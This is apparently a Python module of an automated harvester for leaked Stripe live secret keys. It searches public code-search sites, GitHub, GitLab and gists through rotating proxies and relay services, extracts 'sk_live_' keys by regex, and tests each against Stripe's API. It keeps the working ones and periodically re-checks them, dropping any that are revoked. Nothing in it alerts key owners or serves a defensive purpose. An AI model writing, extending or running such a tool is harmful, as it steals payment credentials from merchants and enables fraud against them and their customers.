import asyncio
import logging
import random
import re

import config
import http_client
import keys
import proxy
import stripe_api

log = logging.getLogger("harvest")

RE = re.compile(r"sk_live_[0-9a-zA-Z]{16,64}")
SEEN: set[str] = set()
RETRY: dict[str, int] = {}
QUEUE: asyncio.Queue = asyncio.Queue(maxsize=40000)
RUN = True
ROUND = 0
LAST = {"found": 0, "verified": 0, "rejected": 0, "src": {}, "wave": 0}

QUERIES = ["sk_live_", "sk_live_51", "sk_live_4", "sk_live_3", "sk_live_5",
           "sk_live_sk", "sk_live_51H", "sk_live_51J"]

BASE = [
    "https://grep.app/api/search?q={q}&page={p}",
    "https://grep.app/api/search?q={q}&page={p}&case=true",
    "https://searchcode.com/api/codesearch_I/?q={q}&p={p}",
    "https://sourcegraph.com/.api/search/stream?q={q}+count:100",
    "https://sourcegraph.com/.api/search/stream?q={q}+file:%5C.json+count:100",
    "https://sourcegraph.com/.api/search/stream?q={q}+file:%5C.env+count:100",
    "https://api.allorigins.win/raw?url=https://grep.app/api/search%3Fq%3D{q}%26page%3D{p}",
    "https://corsproxy.io/?https://grep.app/api/search?q={q}&page={p}",
    "https://r.jina.ai/https://grep.app/search?q={q}&page={p}",
    "https://r.jina.ai/https://github.com/search?q={q}&type=code&p={p}",
    "https://r.jina.ai/https://sourcegraph.com/search?q={q}",
    "https://r.jina.ai/https://searchcode.com/?q={q}&p={p}",
    "https://r.jina.ai/https://gitlab.com/search?search={q}&page={p}",
    "https://r.jina.ai/https://gist.github.com/search?q={q}&p={p}",
    "https://r.jina.ai/https://duckduckgo.com/html/?q=%22{q}%22",
    "https://r.jina.ai/https://grep.app/api/search?q={q}&page={p}",
]


def _urls() -> list[str]:
    out = []
    for q in QUERIES:
        for p in range(1, config.HARVEST_PAGES + 1):
            for t in BASE:
                if "{p}" in t:
                    out.append(t.format(q=q, p=p))
    return out


def _push(k: str) -> None:
    try:
        QUEUE.put_nowait(k)
    except asyncio.QueueFull:
        pass


async def _scan(url: str):
    px = await proxy.pick()
    if config.STRICT_PROXY and not px:
        return url, 0, 0
    try:
        r = await http_client.get(url, proxy=px or None, timeout=16)
    except Exception:
        if px:
            proxy.drop(px)
        return url, 0, 0
    if r.status != 200 or not r.text:
        return url, r.status, 0
    if len(SEEN) > config.SEEN_CAP:
        SEEN.clear()
    n = 0
    for k in RE.findall(r.text):
        if k in SEEN:
            continue
        SEEN.add(k)
        _push(k)
        n += 1
    return url, r.status, n


async def wave() -> int:
    global ROUND
    ROUND += 1
    LAST["wave"] = ROUND
    urls = _urls()
    random.shuffle(urls)
    urls = urls[:160]
    sem = asyncio.Semaphore(22)

    async def one(u):
        async with sem:
            url, st, n = await _scan(u)
            LAST["src"][url[:56]] = st
            return n

    found = sum(await asyncio.gather(*(one(u) for u in urls)))
    LAST["found"] = found
    if found:
        log.info("wave %d: +%d", ROUND, found)
    return found


async def _verify(k: str) -> None:
    px = await proxy.pick()
    r = await stripe_api.auth(k, px or None)
    st = r.get("status")
    if st == 200:
        await keys.add(k, 2)
        LAST["verified"] += 1
    elif st == 401:
        LAST["rejected"] += 1
    else:
        c = RETRY.get(k, 0)
        if c < 2:
            RETRY[k] = c + 1
            await asyncio.sleep(1.2)
            _push(k)


async def _worker(n: int) -> None:
    while True:
        k = await QUEUE.get()
        try:
            await _verify(k)
        except Exception as e:
            log.warning("worker %d: %s", n, e)
        finally:
            QUEUE.task_done()


async def loop() -> None:
    while True:
        if RUN:
            try:
                await wave()
                await keys.wipe(300)
            except Exception as e:
                log.warning("wave: %s", e)
        await asyncio.sleep(config.HARVEST_WAVE)


async def revalidate() -> None:
    while True:
        await asyncio.sleep(config.REVALIDATE)
        pool = keys.tier2()
        if not pool:
            continue
        for k in random.sample(pool, min(30, len(pool))):
            r = await stripe_api.auth(k, await proxy.pick() or None)
            if r.get("status") == 401:
                await keys.remove(k)


async def bootstrap() -> None:
    if not config.SEED_KEYS:
        return
    for k in config.SEED_KEYS.split(","):
        k = k.strip()
        if k.startswith("sk_live_") and k not in SEEN:
            SEEN.add(k)
            _push(k)


def start() -> None:
    global RUN
    RUN = True


def stop() -> None:
    global RUN
    RUN = False